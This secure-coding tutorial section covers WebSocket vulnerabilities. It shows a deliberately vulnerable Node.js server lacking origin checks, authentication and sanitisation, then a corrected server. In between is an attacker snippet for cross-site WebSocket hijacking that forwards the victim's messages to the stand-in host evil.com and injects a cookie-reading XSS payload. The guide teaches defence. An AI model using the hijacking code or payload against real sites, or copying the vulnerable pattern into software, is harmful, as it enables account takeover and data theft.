# 24. WEBSOCKET VULNERABILITIES

**OWASP Category:** Part of A01:2021 — Broken Access Control
**PortSwigger Lab:** WebSockets
**CWE:** CWE-1385

---

## The Vulnerable Code

```javascript
// VULNERABLE — No origin check, no authentication on WebSocket

const WebSocket = require('ws');
const wss = new WebSocket.Server({ port: 8080 });

wss.on('connection', (ws, req) => {
    // Problem 1: No Origin header validation
    // Problem 2: No authentication
    // Problem 3: User input reflected to all clients (XSS)

    ws.on('message', (message) => {
        const data = JSON.parse(message);

        // Broadcast to all clients — no sanitization
        wss.clients.forEach(client => {
            client.send(JSON.stringify({
                user: data.user,
                message: data.message  // Could contain <script>alert(1)</script>
            }));
        });
    });
});
```

**What an attacker does:**

```javascript
// Cross-Site WebSocket Hijacking
// Attacker's page connects to victim's WebSocket
// with victim's cookies

const ws = new WebSocket('wss://target.com/chat');
// Browser sends cookies automatically for WebSocket connections

ws.onopen = () => {
    // Read victim's messages
    ws.onmessage = (event) => {
        fetch('https://evil.com/steal', {
            method: 'POST',
            body: event.data
        });
    };

    // Send messages as victim
    ws.send(JSON.stringify({
        message: '<img src=x onerror=alert(document.cookie)>'
    }));
};
```

---

## Fix — Origin Validation + Authentication

```javascript
// FIXED — Secure WebSocket server

const WebSocket = require('ws');
const DOMPurify = require('dompurify');

const ALLOWED_ORIGINS = new Set([
    'https://shop.example.com',
    'https://admin.example.com'
]);

const wss = new WebSocket.Server({
    port: 8080,
    verifyClient: (info, callback) => {
        // Check 1: Origin validation
        const origin = info.origin || info.req.headers.origin;
        if (!ALLOWED_ORIGINS.has(origin)) {
            callback(false, 403, 'Origin not allowed');
            return;
        }

        // Check 2: Authentication (validate session token)
        const cookies = parseCookies(info.req.headers.cookie);
        const session = validateSession(cookies.sessionid);
        if (!session) {
            callback(false, 401, 'Unauthorized');
            return;
        }

        // Attach user to request for later use
        info.req.user = session.user;
        callback(true);
    }
});

wss.on('connection', (ws, req) => {
    ws.user = req.user;

    ws.on('message', (message) => {
        let data;
        try {
            data = JSON.parse(message);
        } catch {
            ws.close(1008, 'Invalid message format');
            return;
        }

        // Sanitize before broadcasting
        const sanitizedMessage = {
            user: ws.user.name,  // Server-side user, not client-supplied
            message: DOMPurify.sanitize(data.message)
        };

        // Broadcast to authorized clients only
        wss.clients.forEach(client => {
            if (client.readyState === WebSocket.OPEN) {
                client.send(JSON.stringify(sanitizedMessage));
            }
        });
    });
});
```
